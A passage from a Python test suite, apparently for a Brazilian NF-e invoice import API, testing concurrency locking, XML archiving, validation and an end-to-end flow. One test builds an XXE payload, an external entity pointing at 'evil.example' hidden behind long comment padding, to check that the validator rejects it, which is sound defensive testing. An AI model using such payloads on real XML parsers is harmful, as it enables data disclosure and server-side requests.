    threads = [threading.Thread(target=worker) for _ in range(2)]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=15)

    assert not errors, f"Exceções inesperadas nas threads: {errors}"
    assert sorted(statuses) in ([201, 400], [201, 409]), f"Statuses obtidos: {statuses}"
    assert 500 not in statuses

    db = SessionLocal()
    try:
        assert db.query(NfeImportada).filter(
            NfeImportada.empresa_id == integrity_ctx["empresa"].id,
            NfeImportada.chave_acesso == chave,
        ).count() == 1
        est_after = db.query(Produto).filter(Produto.id == integrity_ctx["prod_ativo_id"]).one().quantidade_estoque
        assert est_after == round(est_before + 7.0, 4)
    finally:
        db.close()


def test_concorrencia_atualizacao_simultanea_mesmo_produto_sem_lost_update(integrity_ctx):
    chave_1 = _new_chave(2041)
    chave_2 = _new_chave(2042)

    db = SessionLocal()
    try:
        est_before = db.query(Produto).filter(Produto.id == integrity_ctx["prod_sec_id"]).one().quantidade_estoque
    finally:
        db.close()

    p1 = _valid_import_payload(
        chave_1,
        [_valid_item(integrity_ctx["prod_sec_id"], codigo_fornecedor="RACE-PROD-1", quantidade_comercial=4.0, atualizar_custo=False, atualizar_vinculo=False)],
    )
    p2 = _valid_import_payload(
        chave_2,
        [_valid_item(integrity_ctx["prod_sec_id"], codigo_fornecedor="RACE-PROD-2", quantidade_comercial=6.0, atualizar_custo=False, atualizar_vinculo=False)],
    )

    barrier = threading.Barrier(2)
    statuses = []
    errors = []
    lock = threading.Lock()

    def worker(payload_req):
        local_client = TestClient(app)
        barrier.wait(timeout=5)
        try:
            r = local_client.post("/api/nfe/importar", json=payload_req, headers=integrity_ctx["headers"])
            with lock:
                statuses.append(r.status_code)
        except Exception as exc:
            with lock:
                errors.append(str(exc))

    t1 = threading.Thread(target=worker, args=(p1,))
    t2 = threading.Thread(target=worker, args=(p2,))
    t1.start()
    t2.start()
    t1.join(timeout=15)
    t2.join(timeout=15)

    assert not errors, f"Exceções inesperadas: {errors}"
    assert statuses == [201, 201], f"Esperado [201, 201], obtido: {statuses}"

    db = SessionLocal()
    try:
        est_after = db.query(Produto).filter(Produto.id == integrity_ctx["prod_sec_id"]).one().quantidade_estoque
        assert est_after == round(est_before + 10.0, 4)
    finally:
        db.close()


def test_lock_deterministico_with_for_update_em_postgresql(integrity_ctx):
    """Comprova via mock de dialeto PostgreSQL que with_for_update e order_by asc são aplicados."""
    chave = _new_chave(2050)
    id_menor = min(integrity_ctx["prod_ativo_id"], integrity_ctx["prod_sec_id"])
    id_maior = max(integrity_ctx["prod_ativo_id"], integrity_ctx["prod_sec_id"])

    # Envia itens em ordem inversa (maior -> menor, mais duplicado)
    req = NfeImportarRequest(
        **_valid_import_payload(
            chave,
            [
                _valid_item(id_maior, codigo_fornecedor="PG-1", atualizar_vinculo=False),
                _valid_item(id_menor, codigo_fornecedor="PG-2", atualizar_vinculo=False),
                _valid_item(id_maior, codigo_fornecedor="PG-3", atualizar_vinculo=False),
            ],
        )
    )

    mock_db = MagicMock()
    mock_bind = MagicMock()
    mock_bind.dialect.name = "postgresql"
    mock_db.get_bind.return_value = mock_bind

    # 1ª query (nota_existente) -> None; 2ª query (produtos lock) -> [prod_menor, prod_maior];
    # demais queries (update produto) -> 1
    q_nota = MagicMock()
    q_nota.filter.return_value.first.return_value = None

    prod_menor = Produto(id=id_menor, empresa_id=integrity_ctx["empresa"].id, nome="P1", tipo="PRODUTO", ativo=True, quantidade_estoque=10.0, custo_unitario=2.0)
    prod_maior = Produto(id=id_maior, empresa_id=integrity_ctx["empresa"].id, nome="P2", tipo="PRODUTO", ativo=True, quantidade_estoque=10.0, custo_unitario=2.0)

    q_prod_lock = MagicMock()
    q_prod_lock.filter.return_value = q_prod_lock
    q_prod_lock.order_by.return_value = q_prod_lock
    q_prod_lock.with_for_update.return_value = q_prod_lock
    q_prod_lock.all.return_value = [prod_menor, prod_maior]

    q_prod_update = MagicMock()
    q_prod_update.filter.return_value.update.return_value = 1

    mock_db.query.side_effect = [
        q_nota,
        q_prod_lock,
        q_prod_update,
        q_prod_update,
        q_prod_update,
    ]

    def fake_flush():
        for call_args in mock_db.add.call_args_list:
            obj = call_args[0][0]
            if isinstance(obj, NfeImportada) and obj.id is None:
                obj.id = 777

    mock_db.flush.side_effect = fake_flush

    res = importar_nfe(
        req=req,
        db=mock_db,
        current_user=integrity_ctx["owner"],
        empresa=integrity_ctx["empresa"],
    )
    assert res.sucesso is True
    q_prod_lock.order_by.assert_called_once()
    order_arg = q_prod_lock.order_by.call_args[0][0]
    assert order_arg.compare(Produto.id.asc())
    assert str(order_arg) == "produtos.id ASC"
    q_prod_lock.with_for_update.assert_called_once()


# ==============================================================================
# 3. PROTEÇÃO XML NO PREVIEW, LOGGING, MAGIC BYTES BUFFER COMPLETO E NITEM
# ==============================================================================

def test_preview_nao_sobrescreve_xml_de_nfe_ja_importada(integrity_ctx):
    chave = _new_chave(3001)
    xml_original = _build_nfe_xml(chave, n_nf="701", c_prod="ORIG-XML-01")
    xml_adulterado = _build_nfe_xml(chave, n_nf="999", c_prod="ADULT-XML-99")

    # 1. Preview inicial arquiva o XML original
    r1 = client.post("/api/nfe/preview-xml", data={"xml_text": xml_original.decode("utf-8")}, headers=integrity_ctx["headers"])
    assert r1.status_code == 200
    assert r1.json()["ja_importada"] is False

    # 2. Importa a NF-e definitivamente
    imp_payload = _valid_import_payload(
        chave,
        [_valid_item(integrity_ctx["prod_ativo_id"], codigo_fornecedor="ORIG-XML-01", atualizar_vinculo=False)],
    )
    r_imp = client.post("/api/nfe/importar", json=imp_payload, headers=integrity_ctx["headers"])
    assert r_imp.status_code == 201

    # 3. Novo preview com XML adulterado de mesma chave NÃO deve sobrescrever o arquivo arquivado
    r2 = client.post("/api/nfe/preview-xml", data={"xml_text": xml_adulterado.decode("utf-8")}, headers=integrity_ctx["headers"])
    assert r2.status_code == 200
    assert r2.json()["ja_importada"] is True

    r_dl = client.get(f"/api/nfe/{chave}/download-xml", headers=integrity_ctx["headers"])
    assert r_dl.status_code == 200
    assert r_dl.content == xml_original


def test_preview_loga_warning_se_storage_falhar_e_mantem_preview_funcional(integrity_ctx, caplog):
    chave = _new_chave(3002)
    xml_novo = _build_nfe_xml(chave, n_nf="702", c_prod="LOG-WARN-01")

    with patch.object(storage_service, "archive_nfe_xml", side_effect=RuntimeError("R2 indisponível")):
        with caplog.at_level("WARNING", logger="gestor_mei.nfe"):
            res = client.post(
                "/api/nfe/preview-xml",
                data={"xml_text": xml_novo.decode("utf-8")},
                headers=integrity_ctx["headers"],
            )

    assert res.status_code == 200
    assert res.json()["chave_acesso"] == chave
    assert any("Falha ao arquivar XML" in rec.message for rec in caplog.records)


def test_validate_magic_bytes_xml_inspeciona_buffer_completo_alem_de_2048_bytes(integrity_ctx):
    chave = _new_chave(3003)
    padding_comentario = "<!-- " + ("A" * 3000) + " -->\n"
    payload_doctype_tardio = (
        f'<?xml version="1.0" encoding="UTF-8"?>\n{padding_comentario}'
        f'<!DOCTYPE nfe [<!ENTITY xxe SYSTEM "http://evil.example/dtd">]>\n'
        f'<nfeProc><NFe><infNFe Id="NFe{chave}"></infNFe></NFe></nfeProc>'
    ).encode("utf-8")

    with pytest.raises(HTTPException) as exc_info:
        validate_magic_bytes_xml(payload_doctype_tardio)
    assert exc_info.value.status_code == 400

    res = client.post(
        "/api/nfe/preview-xml",
        files={"file": ("tardio.xml", payload_doctype_tardio, "text/xml")},
        headers=integrity_ctx["headers"],
    )
    assert res.status_code == 400
    assert "DTD" in res.json()["detail"]

    # XML válido com comentário longo (> 2048 bytes) sem DTD/ENTITY continua aceito
    xml_valido_longo = _build_nfe_xml(chave, n_nf="703", extra_before_root=padding_comentario)
    res_ok = client.post(
        "/api/nfe/preview-xml",
        files={"file": ("valido_longo.xml", xml_valido_longo, "text/xml")},
        headers=integrity_ctx["headers"],
    )
    assert res_ok.status_code == 200
    assert res_ok.json()["chave_acesso"] == chave


@pytest.mark.parametrize("bad_nitem", ["abc", "0", "-3", "1.5"])
def test_parser_e_preview_rejeitam_nitem_invalido_sem_http_500(integrity_ctx, bad_nitem):
    chave = _new_chave(3004)
    xml_bad_nitem = _build_nfe_xml(chave, n_nf="704", n_item_1=bad_nitem)

    with pytest.raises(NfeParserError):
        parse_nfe_xml(xml_bad_nitem)

    res = client.post(
        "/api/nfe/preview-xml",
        data={"xml_text": xml_bad_nitem.decode("utf-8")},
        headers=integrity_ctx["headers"],
    )
    assert res.status_code == 400
    assert "nItem" in res.json()["detail"]


# ==============================================================================
# 4. REGRESSÃO FUNCIONAL PONTA A PONTA
# ==============================================================================

def test_regressao_funcional_fluxo_completo_nfe_sem_quebrar_contrato(integrity_ctx):
    chave = _new_chave(4001)
    c_prod = f"E2E-{uuid.uuid4().hex[:6]}"
    xml_bytes = _build_nfe_xml(chave, n_nf="888", c_prod=c_prod)

    db = SessionLocal()
    try:
        est_before = db.query(Produto).filter(Produto.id == integrity_ctx["prod_ativo_id"]).one().quantidade_estoque
    finally:
        db.close()

    # 1. Preview
    r_prev = client.post(
        "/api/nfe/preview-xml",
        files={"file": ("nota_e2e.xml", xml_bytes, "text/xml")},
        headers=integrity_ctx["headers"],
    )
    assert r_prev.status_code == 200
    prev = r_prev.json()
    assert prev["chave_acesso"] == chave
    assert prev["ja_importada"] is False
    assert len(prev["itens"]) == 1

    # 2. Importação (simulando De-Para com fator 12)
    item_prev = prev["itens"][0]
    imp_payload = {
        "chave_acesso": prev["chave_acesso"],
        "numero_nota": prev["numero_nota"],
        "serie": prev["serie"],
        "data_emissao": prev["data_emissao"],
        "valor_total": prev["valor_total"],
        "fornecedor_cnpj": prev["fornecedor"]["cnpj"],
        "fornecedor_nome": prev["fornecedor"]["nome"],
        "fornecedor_uf": prev["fornecedor"]["uf"],
        "itens": [
            {
                "produto_id": integrity_ctx["prod_ativo_id"],
                "codigo_fornecedor": item_prev["codigo_fornecedor"],
                "descricao_fornecedor": item_prev["descricao_fornecedor"],
                "unidade_comercial": item_prev["unidade_comercial"],
                "quantidade_comercial": item_prev["quantidade_comercial"],
                "fator_conversao": 12.0,
                "valor_unitario": item_prev["valor_unitario"],
                "valor_total": item_prev["valor_total"],
                "atualizar_custo": True,
                "atualizar_vinculo": True,
            }
        ],
    }
    r_imp = client.post("/api/nfe/importar", json=imp_payload, headers=integrity_ctx["headers"])
    assert r_imp.status_code == 201, r_imp.text
    imp_data = r_imp.json()
    assert imp_data["sucesso"] is True
    assert imp_data["produtos_atualizados"][0]["quantidade_adicionada"] == 36.0
    assert imp_data["produtos_atualizados"][0]["quantidade_nova"] == round(est_before + 36.0, 4)

    # 3. Histórico, Vínculo e Download XML
    r_hist = client.get(f"/api/nfe/historico/{imp_data['nfe_id']}", headers=integrity_ctx["headers"])
    assert r_hist.status_code == 200
    assert r_hist.json()["chave_acesso"] == chave

    r_vinc = client.get("/api/nfe/vinculos", headers=integrity_ctx["headers"])
    assert r_vinc.status_code == 200
    assert any(v["codigo_fornecedor"] == c_prod and v["fator_conversao"] == 12.0 for v in r_vinc.json())

    r_dl = client.get(f"/api/nfe/{chave}/download-xml", headers=integrity_ctx["headers"])
    assert r_dl.status_code == 200
    assert r_dl.content == xml_bytes
